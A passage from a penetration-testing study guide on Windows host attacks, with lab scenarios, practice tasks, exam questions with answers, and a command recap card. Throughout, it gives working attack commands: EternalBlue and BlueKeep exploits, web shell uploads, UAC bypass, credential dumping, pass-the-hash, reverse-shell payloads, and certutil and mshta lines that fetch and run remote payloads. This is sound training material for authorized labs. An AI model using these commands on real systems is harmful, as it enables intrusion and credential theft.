URL, the identity from `whoami`, and the flag value.

**If the web shell is blocked:** switch to the Meterpreter ASP payload and
the `iis_webdav_upload_asp` module (see 3.9). The module uploads as
`.txt` and renames with `MOVE`, which defeats extension filters.

### Scenario B: EternalBlue to Credential Dump to a Second Host

**Goal:** exploit an unpatched SMBv1 host, escalate to SYSTEM, dump
hashes, and reuse them on a second host.

**Starting point:** `10.10.10.12`, a Windows Server 2008 R2 machine, and
`10.10.10.7`, a Windows 7 machine, both reachable.

```bash
nmap -sV -p 445 -O 10.10.10.12
```

Reason: confirm SMB and the version. Server 2008 R2 is on the MS17-010
affected list (see 3.13).

```bash
nmap -p 445 --script smb-vuln-ms17-010 10.10.10.12
```

Reason: get a `VULNERABLE` verdict before you risk an exploit (see 3.15).

```bash
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.10.10.12
set LHOST 10.10.10.10
exploit
```

Reason: the module checks and exploits in one run (see 3.14).

```bash
getuid
sysinfo
```

Reason: confirm SYSTEM and record the build. EternalBlue gives SYSTEM
directly, so no privilege escalation step is needed.

```bash
load kiwi
creds_all
lsa_dump_sam
```

Reason: dump the local hashes. You need the Administrator NTLM hash (see
3.29).

```bash
crackmapexec smb 10.10.10.7 -u Administrator -H <ntlm_hash>
```

Reason: test the hash on the second host. `(Pwn3d!)` means it works (see
3.30).

```bash
use exploit/windows/smb/psexec
set RHOSTS 10.10.10.7
set SMBUser Administrator
set SMBPass <ntlm_hash>
set target Native\ upload
exploit
```

Reason: turn the hash into a Meterpreter session on the second host (see
3.30).

**What you write down:** the build of the first host, the hash, the second
host's name, and the new session number.

**If EternalBlue fails:** try AutoBlue (see 3.15), or pivot to a
credential attack with `smb_login` (see 3.11). A failed EternalBlue can
leave the host unstable, so check that 445 still answers before you
retry.

### Scenario C: Web App to SYSTEM to Lateral Movement

**Goal:** start from a vulnerable web application, escalate through UAC
and token theft, dump credentials, and reach a second host.

**Starting point:** `10.2.22.220`, a Windows host running Rejetto HFS on
port 80.

```bash
nmap 10.2.22.220
```

Reason: confirm port 80 and the surrounding Windows services (see 3.23).

```bash
setg RHOSTS 10.2.22.220
use exploit/windows/http/rejetto_hfs_exec
exploit
```

Reason: get a session as the user who runs HFS (see 3.23).

```bash
sysinfo
pgrep explorer
migrate <explorer_pid>
getuid
```

Reason: move to a 64-bit process and identify the account. Expect a
normal user such as `VICTIM\admin`.

```bash
shell
net user admin password123
```

Reason: prove the account is not privileged. `System error 5` is the
before-state for your report (see 3.23).

```bash
upload backdoor.exe
upload /root/Desktop/tools/UACME/Akagi64.exe
shell
.\Akagi64.exe 23 C:\Temp\backdoor.exe
```

Reason: bypass UAC and launch the payload at high integrity (see 3.22 and
3.23).

```bash
ps
migrate -N winlogon.exe
getuid
```

Reason: convert Administrator into SYSTEM by moving into a SYSTEM process
(see 3.23).

```bash
load kiwi
lsa_dump_sam
creds_all
```

Reason: dump hashes now that you are SYSTEM (see 3.29).

```bash
crackmapexec smb 10.2.28.132 -u Administrator -H <ntlm_hash> -x "ipconfig"
```

Reason: test the hash on the next host and collect its network position
(see 3.30).

```bash
smbclient //10.2.28.132/C$ -U Administrator
ls
cd Users/Administrator/Desktop
get flag4.txt
```

Reason: read files from the administrative share (see 3.30).

**What you write down:** the pre-escalation user, the post-escalation
user, the hash, the second host's IP and hostname, and the flag.

**If UACME method 23 fails:** read the UACME method table and try another
method that matches the Windows build (see 3.22). If the account is not a
local administrator, skip UAC entirely and look for
`SeImpersonatePrivilege` with incognito (see 3.24).

## 5. Decision Guide and Exam Strategy

### If I see X, I try Y

| Signal | First action | Block |
|--------|--------------|-------|
| 80 open, IIS, PROPFIND allowed | http-enum, then Hydra, then davtest | 3.5 |
| `/webdav/` returns 401 | Hydra `http-get`, then cadaver | 3.6 |
| 445 open, no version | `smb_login` with common users | 3.11 |
| 445 open, Server 2008 or 7 | `smb-vuln-ms17-010`, then EternalBlue | 3.13 |
| 3389 open | Hydra `rdp://`, then xfreerdp | 3.16 |
| No 3389 but a strange high port | `rdp_scanner` on that port | 3.16 |
| 5985 or 5986 open | crackmapexec winrm, then evil-winrm | 3.18 |
| Session as a normal user | `getsystem`, then suggester | 3.20 |
| Session as LOCAL SERVICE | `getprivs`, then incognito | 3.24 |
| Session as Administrator | migrate to SYSTEM, then kiwi | 3.29 |
| UAC prompt, user in admins group | UACME with a method number | 3.22 |
| `C:\Windows\Panther` readable | download unattend.xml, base64 decode | 3.27 |
| Hash in hand, second host | crackmapexec `-H`, then psexec | 3.30 |
| Need to hide a payload | ADS with `type ... > file:stream` | 3.25 |

### Enumeration checklist for this module

Work top to bottom. Stop when you have a session, then restart from the
top on the new host.

1. Full TCP scan with service versions. Do not skip high ports.
2. For every web port: server header, title, methods, `http-enum`.
3. For 445: SMB version, signing, null session, user list, share list.
4. For 3389 or any suspected RDP port: `rdp_scanner`.
5. For 5985/5986: WinRM endpoint and version.
6. For every service: default credentials, then a short brute-force.
7. For every version: search for a matching exploit.
8. After a session: `sysinfo`, `getuid`, `getprivs`, `ipconfig`.
9. After escalation: `getuid`, `getprivs`, `hashdump` or kiwi.
10. After dumping: test each hash on every other host in scope.

### Twelve traps

1. `EXEC txt SUCCEED` in davtest is not code execution. Look for `asp`.
2. `WebDAV type: Unknown` does not mean WebDAV is absent. Trust the
   method list.
3. `Service start timed out` from PsExec is often a success. Check for the
   session.
4. `getsystem` failing does not mean the host is patched. It means the
   four built-in techniques failed.
5. A `[+]` from `local_exploit_suggester` is a candidate, not a guarantee.
   Confirm with `getuid`.
6. `bypassuac_*` modules need your user in the local administrators group.
7. `impersonate_token` alone is not enough. Migrate into a process the
   target user owns.
8. BlueKeep with `target 0` usually aborts with `bad-config`. Pick the
   hypervisor.
9. `smbclient //host/administrator` is a share name error. Use `C$`.
10. `whoami /privs` is invalid. The flag is `/priv`.
11. A misspelled username produces `STATUS_LOGON_FAILURE`, the same error
    as a wrong password.
12. Base64 is not encryption. Decode it.

### How to take notes in the lab

Keep one table per host. Fill it in as you go, not at the end.

| Field | Example value |
|-------|---------------|
| IP and hostname | 10.2.18.45, SERVER |
| OS and build | Server 2019, 10.0.17763 |
| Open ports | 5985 |
| Credential found | administrator:tinkerbell |
| Identity reached | server\administrator |
| Hash dumped | e3c61a68f1b89ee6c8ba9507378dc88d |
| Flag or file | flag4.txt = bf0e19c4... |

Add a second table for credentials, with columns for username, secret,
type (password or hash), source host, and hosts tested. That table is what
stops you from re-testing the same hash five times.

### Turning findings into answers

**Multiple choice.** The question usually describes a situation and asks
for the tool or the next step. Match the service to the block: WebDAV
means davtest or cadaver, SMB means psexec, RDP means xfreerdp, WinRM
means evil-winrm. If two answers look right, pick the one that matches the
port in the question.

**Dynamic value or flag.** The question wants an exact string. Copy it
from the terminal, do not retype it. Hashes are 32 hex characters, flags
are often 32 hex characters too, and a single wrong character fails the
answer. Use `cat` and copy, or write to a file and read it back.

**Fill in the blank.** The question wants a short value: a port number, a
user name, a path, a method name, a privilege name. Answer with the exact
spelling from the tool output. `SeImpersonatePrivilege` is not
`SeImpersonate`, and `NT AUTHORITY\SYSTEM` is not `SYSTEM`.

> **EXAM TIP:** If a question asks for a value you have not seen, you have
> not finished enumerating. Go back to the checklist rather than guessing.

## 6. Practice

Twenty-two lab-style tasks, then ten exam-style questions. The answer key
follows all of them. Every IP here is a fake lab address. Use only systems
you are authorized to test.

### Lab Tasks

**Task 1: Confirm WebDAV on an IIS server**

Scenario: `10.2.17.124` runs IIS. You suspect WebDAV.

What to do: run a service scan with default scripts, then a targeted
enumeration.

```bash
nmap -sV -sC 10.2.17.124
nmap -sV -p 80 --script=http-enum 10.2.17.124
```

Expected output: `Microsoft IIS httpd 10.0`, a method list containing
`PROPFIND`, and `/webdav/: Potentially interesting folder (401
Unauthorized)`.

How to get the answer: the WebDAV path is the folder in the `http-enum`
line. The status code is the number in parentheses.

**Task 2: Brute-force the WebDAV login**

Scenario: `/webdav/` returns 401 with Basic auth.

What to do: run Hydra with the Metasploit wordlists, then narrow to a
single user.

```bash
hydra -L /usr/share/wordlists/metasploit/common_users.txt \
-P /usr/share/wordlists/metasploit/common_passwords.txt \
10.2.17.124 http-get /webdav/
```

Expected output: either `0 valid password found`, or a line with
`login:` and `password:`.

How to get the answer: the credential is the `login` and `password` pair.
If the run finds nothing, try a known username with a short list.

**Task 3: Test upload and execution with davtest**

Scenario: you have `bob:password_123321` and the path `/webdav/`.

What to do: run davtest without credentials, then with them.

```bash
davtest -url http://10.2.17.124/webdav
davtest -auth bob:password_123321 -url http://10.2.17.124/webdav
```

Expected output: `OPEN FAIL` then `OPEN SUCCEED`, a `DavTestDir_*`
folder, eleven `PUT ... SUCCEED` lines, and `EXEC` results.

How to get the answer: the extension that executes is the one with
`EXEC <ext> SUCCEED` where the server runs code, normally `asp` or
`aspx`. Ignore `EXEC txt SUCCEED`.

**Task 4: Upload a web shell with cadaver**

Scenario: davtest confirmed `.asp` execution.

What to do: open the collection and upload the Kali ASP shell.

```bash
cadaver http://10.2.17.124/webdav
put /usr/share/webshells/asp/webshell.asp
```

Expected output: `Uploading ... to '/webdav/webshell.asp'` and
`Progress: 100.0% of 1362 bytes succeeded`.

How to get the answer: the URL is the WebDAV path plus the file name,
`http://10.2.17.124/webdav/webshell.asp`. Run it with `?cmd=whoami` to
confirm.

**Task 5: Automate the WebDAV upload with Metasploit**

Scenario: same target, but you want a Meterpreter session.

What to do: use the WebDAV upload module.

```bash
use exploit/windows/iis/iis_webdav_upload_asp
set HttpUsername bob
set HttpPassword password_123321
set RHOSTS 10.2.30.233
set PATH /webdav/metasploit.asp
exploit
```

Expected output: `Uploading ... to /webdav/metasploit.txt`, `Moving ...
to /webdav/metasploit.asp`, `Executing ...`, and a session.

How to get the answer: the remote path is the `PATH` value. The session
number is in the `Meterpreter session N opened` line.

**Task 6: Brute-force SMB logins**

Scenario: `10.2.24.221` has 445 open.

What to do: run the Metasploit SMB login scanner.

```bash
service postgresql start && msfconsole
use auxiliary/scanner/smb/smb_login
set USER_FILE /usr/share/metasploit-framework/data/wordlists/\
common_users.txt
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/\
unix_passwords.txt
set RHOSTS 10.2.24.221
set VERBOSE false
run
```

Expected output: four `[+] Success:` lines, one of them ending with
`Administrator`.

How to get the answer: the administrator credential is the `[+]` line
with the trailing group name. The password is the value after the colon.

**Task 7: Get a SYSTEM shell with psexec.py**

Scenario: you have `administrator:qwertyuiop`.

What to do: run Impacket psexec.

```bash
psexec.py Administrator@10.2.24.221 cmd.exe
```

Expected output: `Found writable share ADMIN$`, `Creating service ...`,
and `nt authority\system` from `whoami`.

How to get the answer: the identity is the `whoami` output. The share is
`ADMIN$`.

**Task 8: Get a Meterpreter session with the psexec module**

Scenario: same credential, but you want Meterpreter.

What to do: use the Metasploit psexec module.

```bash
use exploit/windows/smb/psexec
set RHOSTS 10.2.24.221
set SMBUser Administrator
set SMBPass qwertyuiop
exploit
```

Expected output: `Service start timed out, OK if running a command`,
then `Meterpreter session 1 opened`.

How to get the answer: the session number is in the opened line. The
timeout warning is not a failure.

**Task 9: Check a host for MS17-010**

Scenario: `10.10.10.12` reports Server 2008 R2 on 445.

What to do: run the Nmap vulnerability script.

```bash
nmap -p 445 --script smb-vuln-ms17-010 10.10.10.12
```

Expected output: `State: VULNERABLE`, `CVE:CVE-2017-0143`, and
`Risk factor: HIGH`.

How to get the answer: the state line is the answer. The CVE is the
identifier.

**Task 10: Exploit MS17-010 with Metasploit**

Scenario: the check returned VULNERABLE.

What to do: run the EternalBlue module.

```bash
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.10.10.12
set LHOST 10.10.10.10
exploit
```

Expected output: `Host is likely VULNERABLE to MS17-010!` with the exact
build, then grooming lines, then a session.

How to get the answer: the build string in the checker line is the OS
version. `getuid` confirms SYSTEM.

**Task 11: Exploit MS17-010 without Metasploit**

Scenario: you must use a standalone tool.

What to do: clone AutoBlue, check, generate shellcode, exploit.

```bash
git clone https://github.com/3ndG4me/AutoBlue-MS17-010
cd AutoBlue-MS17-010
python3 eternal_checker.py 10.10.10.12
```

Expected output: a vulnerable verdict from the checker.

How to get the answer: the checker's verdict. The exploit script names
vary by repository version, so read the README.

**Task 12: Find RDP on a non-standard port**

Scenario: `10.2.24.86` has no 3389 but has 3333 open.

What to do: confirm the service with the RDP scanner.

```bash
use auxiliary/scanner/rdp/rdp_scanner
set RHOSTS 10.2.24.86
set RPORT 3333
run
```

Expected output: `Detected RDP on 10.2.24.86:3333 (Windows version:
6.3.9600) (Requires NLA: Yes)`.

How to get the answer: the Windows version is in parentheses. The port is
in the message.

**Task 13: Brute-force RDP and log in**

Scenario: RDP is on 3333.

What to do: run Hydra, then xfreerdp.

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/\
common_users.txt -P /usr/share/metasploit-framework/data/wordlists/\
unix_passwords.txt rdp://10.2.24.86 -s 3333
xfreerdp /u:administrator /p:qwertyuiop /v:10.2.24.86:3333
```

Expected output: a `[3333][rdp] host: ... login: ... password: ...` line,
then a desktop session with a certificate warning.

How to get the answer: the credential is in the Hydra hit line. The
computer name is the certificate common name.

**Task 14: Check for BlueKeep and pick a target**

Scenario: `10.10.10.7` is a Windows 7 VM on VirtualBox.

What to do: run the exploit, read the abort, list targets, set the right
one.

```bash
use exploit/windows/rdp/cve_2019_0708_bluekeep_rce
set RHOSTS 10.10.10.7
set LHOST 10.10.10.10
exploit
show targets
set target 2
exploit
```

Expected output: `The target is vulnerable`, then
`Exploit aborted due to failure: bad-config`, then the target list, then
the grooming lines.

How to get the answer: the target ID for VirtualBox 6 is 2. The CVE is
CVE-2019-0708.

**Task 15: Brute-force WinRM and run a command**

Scenario: `10.2.18.45` has 5985 open.

What to do: use crackmapexec.

```bash
crackmapexec winrm 10.2.18.45 -u administrator \
-p /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
crackmapexec winrm 10.2.18.45 -u administrator -p tinkerbell \
-x "systeminfo"
```

Expected output: `administrator:tinkerbell (Pwn3d!)` and a `systeminfo`
dump.

How to get the answer: the OS name and build are in the `systeminfo`
output. `(Pwn3d!)` confirms administrative access.

**Task 16: Open an interactive WinRM shell**

Scenario: same credential.

What to do: use evil-winrm.

```bash
evil-winrm.rb -u administrator -p 'tinkerbell' -i 10.2.18.45
```

Expected output: a PowerShell prompt, then `whoami` returns
`server\administrator`.

How to get the answer: the identity is the `whoami` output. `ipconfig`
gives the network position.

**Task 17: Find a privilege escalation path**

Scenario: you have a Meterpreter session as `Win7-PC\Accountant`.

What to do: try `getsystem`, then the suggester.

```bash
getsystem
background
use post/multi/recon/local_exploit_suggester
set SESSION 3
run
```

Expected output: four failed `getsystem` techniques, then a list of `[+]`
candidates.

How to get the answer: the candidate list. Rule out `bypassuac_*` if the
user is not a local administrator.

**Task 18: Run a kernel exploit by hand**

Scenario: the suggester named MS16-135 and Exploit-DB 41015.

What to do: upload and run with the OS argument.

```bash
cd Temp\\
upload ~/Downloads/41015.exe
shell
.\41015.exe
.\41015.exe 7
whoami
```

Expected output: the OS menu, then `nt authority\system`.

How to get the answer: the argument for Windows 7 is `7`. The proof is
`whoami`.

**Task 19: Bypass UAC**

Scenario: you have a session as a user in the local administrators group.

What to do: confirm group membership, upload, run the bypass.

```bash
net localgroup administrators
upload backdoor.exe
upload /root/Desktop/tools/UACME/Akagi64.exe
shell
.\Akagi64.exe 23 C:\Temp\backdoor.exe
```

Expected output: the user listed under administrators, then a new session
with the full privilege set.

How to get the answer: the method number is 23. The proof is
`SeDebugPrivilege` in `getprivs`.

**Task 20: Impersonate an Administrator token**

Scenario: you have a session as `NT AUTHORITY\LOCAL SERVICE`.

What to do: load incognito, list, impersonate, migrate.

```bash
getprivs
load incognito
list_tokens -u
impersonate_token "ATTACKDEFENSE\Administrator"
pgrep explorer
migrate 3512
getuid
```

Expected output: `SeImpersonatePrivilege` present, a delegation token for
Administrator, then `ATTACKDEFENSE\Administrator` from `getuid`.

How to get the answer: the token name is the answer. Migration is what
makes it permanent.

**Task 21: Hide a payload in an alternate data stream**

Scenario: you have a shell on an NTFS host.

What to do: create the stream, confirm it is hidden, recover it.

```bash
type payload.exe > windowslog.txt:winpeas.exe
dir
dir /r
more < windowslog.txt:winpeas.exe > recovered.exe
```

Expected output: `windowslog.txt` is small in `dir`, the stream appears
in `dir /r`, and `recovered.exe` runs.

How to get the answer: `dir /r` shows the stream name. The carrier file
size does not change.

**Task 22: Read credentials from unattend.xml**

Scenario: you have a session as `student` on `PRIV-ESC`.

What to do: find the file, download it, decode the password.

```bash
ls C:\\Windows\\Panther
download unattend.xml
cat unattend.xml
```

Then on Kali:

```bash
echo QWRtaW5AMTIz | base64 -d
```

Expected output: `<Username>administrator</Username>` and
`<Value>QWRtaW5AMTIz</Value>`, then `Admin@123`.

How to get the answer: the decoded value is the password. The username is
in the `Username` element.

### Exam-Style Questions

**Question 1 (multiple choice).** Which HTTP method most reliably
indicates that WebDAV is enabled on an IIS server?

A. GET
B. POST
C. PROPFIND
D. HEAD

**Question 2 (multiple choice).** Which port does WinRM use for HTTP by
default?

A. 5985
B. 5986
C. 3389
D. 445

**Question 3 (fill in the blank).** The Metasploit module that automates
a WebDAV ASP upload is
`exploit/windows/iis/________________________`.

**Question 4 (find the value).** You run `lsa_dump_sam` and see:

```text
RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: e3c61a68f1b89ee6c8ba9507378dc88d
```

What is the NTLM hash of the Administrator account?

**Question 5 (multiple choice).** A session reports
`NT AUTHORITY\LOCAL SERVICE` and `getprivs` shows
`SeImpersonatePrivilege`. What is the most direct next step?

A. Run `getsystem`
B. Load incognito and impersonate a token
C. Run a kernel exploit
D. Dump the SAM with `hashdump`

**Question 6 (fill in the blank).** The Windows file that often contains
the local Administrator password in base64 is
`C:\Windows\Panther\____________`.

**Question 7 (multiple choice).** Why does the BlueKeep exploit abort with
`bad-config` when `target 0` is used?

A. The target is patched
B. The credentials are wrong
C. The module cannot identify the hypervisor for kernel offsets
D. Port 3389 is filtered

**Question 8 (find the value).** You run
`crackmapexec smb 10.2.28.132 -u Administrator -H <hash>` and see:

```text
10.2.28.132  445  ATTACKDEFENSE  [+] AttackDefense\Administrator
e3c61a68f1b89ee6c8ba9507378dc88d (Pwn3d!)
```

What does `(Pwn3d!)` tell you?

**Question 9 (fill in the blank).** The privilege required to create a
process under another user's security context is
`________________________`.

**Question 10 (multiple choice).** Which command lists alternate data
streams on an NTFS volume?

A. `dir`
B. `dir /a`
C. `dir /r`
D. `dir /s`

### Answer Key

**1. C.** `PROPFIND` is a WebDAV-only method. `GET`, `POST`, and `HEAD`
exist on every web server. `PUT` and `DELETE` are also WebDAV signals but
are less specific, because some applications allow them.

**2. A.** 5985 is HTTP, 5986 is HTTPS. 3389 is RDP and 445 is SMB.

**3.** `iis_webdav_upload_asp`. The full path is
`exploit/windows/iis/iis_webdav_upload_asp`.

**4.** `e3c61a68f1b89ee6c8ba9507378dc88d`. Copy it exactly; a single wrong
hex character fails the answer.

**5. B.** `SeImpersonatePrivilege` is the token theft privilege. LOCAL
SERVICE usually holds it, and an Administrator token is often available
on an interactive host. `getsystem` may also work, but the privilege you
just confirmed points directly at impersonation.

**6.** `Unattend.xml`. The other common name is `Autounattend.xml`.

**7. C.** The kernel offsets depend on the virtualisation platform, so
the module needs an explicit target. The check already confirmed the host
is vulnerable, so A is wrong.

**8.** The credential has administrative rights on that host, so you can
execute commands, not just authenticate. It does not mean SYSTEM; you
still need PsExec or a migration to reach SYSTEM.

**9.** `SeImpersonatePrivilege`. The related privileges are
`SeAssignPrimaryToken` and `SeCreateToken`.

**10. C.** `dir /r` shows streams. `dir` alone hides them, `/a` shows
hidden files but not streams, and `/s` recurses into subdirectories.

## 7. Recap Card and Flashcards

### Recap Card

One line per command, ready to copy. The section number is where the
command is fully explained. Placeholders are in angle brackets.

```text
# Discovery
nmap -sV -sC <ip>                    # 3.5  services + default scripts
nmap -p 80 --script http-enum <ip>   # 3.5  find /webdav/
nmap -p 80 --script http-webdav-scan <ip>  # 3.5  WebDAV methods
nmap -p 445 --script smb-vuln-ms17-010 <ip>  # 3.15  MS17-010 check
nmap -sV -p 445 -O <ip>              # 3.15  SMB version + OS
nmap -sV <ip>                        # 3.16  find RDP on any port

# WebDAV
hydra -L <users> -P <pass> <ip> http-get /webdav/  # 3.6
davtest -url http://<ip>/webdav      # 3.7  unauthenticated test
davtest -auth <u>:<p> -url http://<ip>/webdav  # 3.7
cadaver http://<ip>/webdav           # 3.8  interactive client
put /usr/share/webshells/asp/webshell.asp  # 3.8  upload shell

# Payloads and handlers
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<ip> \
LPORT=1234 -f asp > shell.asp        # 3.9  ASP payload
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<ip> \
LPORT=1234 -f exe > backdoor.exe     # 3.22  EXE payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ip> \
LPORT=1234 -f exe > payload.exe      # 3.27  x64 payload
use multi/handler                    # 3.9  catch the callback
set payload windows/meterpreter/reverse_tcp  # 3.9
set LHOST <ip>                       # 3.9
set LPORT 1234                       # 3.9
run                                  # 3.9

# WebDAV via Metasploit
use exploit/windows/iis/iis_webdav_upload_asp  # 3.9
set HttpUsername <u>                 # 3.9
set HttpPassword <p>                 # 3.9
set PATH /webdav/metasploit.asp      # 3.9
exploit                              # 3.9

# SMB
use auxiliary/scanner/smb/smb_login  # 3.11
set USER_FILE <path>                 # 3.11
set PASS_FILE <path>                 # 3.11
set VERBOSE false                    # 3.11
psexec.py <user>@<ip> cmd.exe        # 3.12  Impacket SYSTEM shell
use exploit/windows/smb/psexec       # 3.12
set SMBUser <user>                   # 3.12
set SMBPass <pass-or-hash>           # 3.12
set target Native\ upload            # 3.30

# EternalBlue
use exploit/windows/smb/ms17_010_eternalblue  # 3.14
python3 eternal_checker.py <ip>      # 3.15  AutoBlue check
python3 eternalblue_exploit7.py <ip> <bin>  # 3.15  AutoBlue exploit

# RDP
use auxiliary/scanner/rdp/rdp_scanner  # 3.16
set RPORT 3333                       # 3.16
hydra -L <users> -P <pass> rdp://<ip> -s 3333  # 3.16
xfreerdp /u:<user> /p:<pass> /v:<ip>:3333  # 3.16

# BlueKeep
use exploit/windows/rdp/cve_2019_0708_bluekeep_rce  # 3.17
show targets                         # 3.17
set target 2                         # 3.17

# WinRM
crackmapexec winrm <ip> -u <user> -p <pass>  # 3.18
crackmapexec winrm <ip> -u <user> -p <pass> -x "whoami"  # 3.18
evil-winrm.rb -u <user> -p '<pass>' -i <ip>  # 3.18
use auxiliary/scanner/winrm/winrm_login  # 3.18
set PASSWORD anything                # 3.18

# Privilege escalation
getsystem                            # 3.20
use post/multi/recon/local_exploit_suggester  # 3.20
set SESSION <n>                      # 3.20
./windows-exploit-suggester.py --database <xls> \
--systeminfo <txt>                   # 3.20
.\41015.exe 7                        # 3.21  MS16-135 for Windows 7
.\Akagi64.exe 23 C:\Temp\backdoor.exe  # 3.22  UAC bypass

# Tokens
load incognito                       # 3.24
list_tokens -u                       # 3.24
impersonate_token "DOMAIN\user"      # 3.24
migrate <pid>                        # 3.24

# Files and credentials
type payload.exe > log.txt:payload.exe  # 3.25  ADS
dir /r                               # 3.25  list streams
base64 -d password.txt               # 3.27  decode unattend password
certutil -urlcache -f http://<ip>/payload.exe payload.exe  # 3.27
runas.exe /user:administrator cmd    # 3.28
use exploit/windows/misc/hta_server  # 3.28
mshta.exe http://<ip>:8080/<name>.hta  # 3.28

# Credential dumping
load kiwi                            # 3.29
creds_all                            # 3.29
lsa_dump_sam                         # 3.29
lsa_dump_secrets                     # 3.29
privilege::debug                     # 3.29
lsadump::sam                         # 3.29
sekurlsa::logonpasswords             # 3.29

# Lateral movement
crackmapexec smb <ip> -u <user> -H <hash>  # 3.30
crackmapexec smb <ip> -u <user> -H <hash> -x "ipconfig"  # 3.30
smbclient //<ip>/C$ -U <user>        # 3.30
```

### Flashcards

```text
Q: What is a host-based attack? | A: An attack on the OS itself.
Q: Name the five key Windows services. | A: IIS, WebDAV, SMB, RDP, WinRM.
Q: Which HTTP method proves WebDAV? | A: PROPFIND.
Q: What does a 401 on /webdav/ mean? | A: It exists and needs credentials.
Q: Which Hydra module attacks Basic auth? | A: http-get.
Q: What does davtest tell you? | A: Which extensions upload and execute.
Q: Is EXEC txt SUCCEED code execution? | A: No, the file was only served.
Q: What is cadaver? | A: A command-line WebDAV client.
Q: Which module automates a WebDAV ASP upload? | A: iis_webdav_upload_asp.
Q: Why does it upload .txt first? | A: To bypass filters, then MOVE to .asp.
Q: Which port does SMB use? | A: TCP 445, and 139 on old hosts.
Q: What are the two SMB auth levels? | A: User and share authentication.
Q: How does PsExec reach SYSTEM? | A: It creates a service as SYSTEM.
Q: Which share does PsExec write to? | A: ADMIN$.
Q: What does (Pwn3d!) mean? | A: The credential has admin rights there.
Q: What is MS17-010? | A: An SMBv1 bug exploited by EternalBlue.
Q: Does EternalBlue need credentials? | A: No, it is pre-authentication.
Q: What is CVE-2019-0708? | A: BlueKeep, a pre-auth RDP kernel bug.
Q: Why pick a BlueKeep target? | A: Kernel offsets depend on the hypervisor.
Q: Which port does WinRM use for HTTPS? | A: 5986.
Q: What tool gives an interactive WinRM shell? | A: evil-winrm.
Q: User mode versus kernel mode? | A: User is restricted, kernel is not.
Q: What does getsystem do? | A: Tries four built-in escalation techniques.
Q: What does local_exploit_suggester return? | A: Candidate local exploits.
Q: What does a [+] mean? | A: A candidate, not a guarantee.
Q: What is required for a UAC bypass? | A: A user in the local admins group.
Q: What is the UACME binary called? | A: Akagi64.exe.
Q: How do you reach SYSTEM? | A: Migrate into a SYSTEM process.
Q: Which privilege enables token theft? | A: SeImpersonatePrivilege.
Q: What follows impersonate_token? | A: Migrate into a process it owns.
Q: What is an alternate data stream? | A: A hidden NTFS stream in a file.
Q: Which command lists ADS? | A: dir /r.
Q: Which hash does Windows use? | A: NTLM, which is MD4 of the password.
Q: Why is LM weak? | A: No salt, uppercase, split into two halves.
Q: Where does unattend.xml live? | A: C:\Windows\Panther\.
Q: Is base64 in unattend.xml encryption? | A: No, it is encoding.
Q: What is pass-the-hash? | A: Logging in with an NTLM hash, not a password.
Q: Which flag passes a hash in crackmapexec? | A: -H.
Q: Which share gives full C: access? | A: C$.
Q: What is the first command after a new session? | A: getuid.
```

## 8. Glossary

- **Access token:** the in-memory object that identifies a process's user
  and privileges.
- **ADS (Alternate Data Stream):** a hidden NTFS stream attached to a
  normal file.
- **ADMIN$:** the SMB share that maps to `C:\Windows`.
- **Akagi64:** the 64-bit UACME binary.
- **AutoBlue:** a standalone toolkit that checks and exploits MS17-010.
- **BlueKeep:** CVE-2019-0708, a pre-authentication RDP kernel bug.
- **Buffer overflow:** writing past the end of allocated memory.
- **C$:** the SMB share that maps to the whole `C:` drive.
- **cadaver:** a command-line WebDAV client.
- **Challenge-response:** authentication where the server sends a random
  value and the client encrypts it with a secret.
- **crackmapexec:** a multi-protocol tool for SMB, WinRM, LDAP, and MSSQL.
- **davtest:** a WebDAV scanner that tests upload and execution.
- **Delegate token:** a token from an interactive login that can be used
  on other systems.
- **EternalBlue:** the exploit for MS17-010.
- **Evil-WinRM:** a Ruby WinRM shell.
- **getsystem:** a Meterpreter command that tries four escalation
  techniques.
- **HFS (Rejetto):** a Windows file server with a remote code execution
  bug in version 2.3m.
- **HTA:** an HTML Application, run by `mshta.exe`.
- **IIS:** Microsoft's web server.
- **Impersonate token:** a token from a non-interactive login, usable only
  on the local system.
- **incognito:** a Meterpreter extension for token theft.
- **Kernel:** the core of the OS with unrestricted hardware access.
- **kiwi:** a Meterpreter extension that wraps mimikatz.
- **Kiwi `creds_all`:** dumps every credential type in one command.
- **LM hash:** the legacy LAN Manager hash, split and uppercased.
- **local_exploit_suggester:** a Metasploit post module that lists local
  exploits.
- **LSASS:** the process that manages authentication and holds tokens.
- **Mimikatz:** a tool that extracts credentials from LSASS memory.
- **MS16-135:** a Windows kernel privilege escalation bug, Exploit-DB
  41015.
- **MS17-010:** the Microsoft bulletin for the SMBv1 bugs EternalBlue
  exploits.
- **NLA:** Network Level Authentication, required before the RDP login
  screen.
- **NTLM hash:** MD4 over the password, used for pass-the-hash.
- **Panther:** the folder that holds Windows setup answer files.
- **Pass-the-hash:** authenticating with a hash instead of a password.
- **PowerUp:** a PowerSploit script that audits local privilege
  escalation paths.
- **PsExec:** a Microsoft tool that runs commands remotely over SMB.
- **RDP:** Microsoft's graphical remote desktop protocol on 3389.
- **SAM:** the database that stores local account hashes.
- **SMB:** the Windows file and printer sharing protocol on 445.
- **SysKey:** the key that protects the SAM database.
- **UAC:** User Account Control, the consent prompt for elevation.
- **UACME:** a toolkit of UAC bypass methods.
- **unattend.xml:** a Windows setup answer file that can contain
  credentials.
- **WebDAV:** HTTP extensions that let users write files to a web server.
- **WinRM:** Windows remote management over HTTP on 5985 or HTTPS on 5986.
- **xfreerdp:** a Linux RDP client.

## 9. Coverage Report

### Page map

| Pages | Topic | Section |
|-------|-------|---------|
| 1 | Course topic overview, 12 topics | 2 |
| 2 | What system/host based attacks are | 3.1 |
| 3-4 | Windows vulnerability history and types | 3.2 |
| 5 | Frequently exploited Windows services | 3.3 |
| 6-7 | IIS, WebDAV, exploitation steps, tools | 3.4 |
| 8-9 | Nmap scan, http-enum, Hydra, davtest | 3.5 to 3.7 |
| 10 | cadaver, msfvenom ASP, handler | 3.8 to 3.9 |
| 11-12 | Session, iis upload search, module run | 3.9 |
| 13-14 | SMB, authentication, PsExec theory | 3.10 |
| 15-17 | Nmap, smb_login, psexec.py, module search | 3.11 to 3.12 |
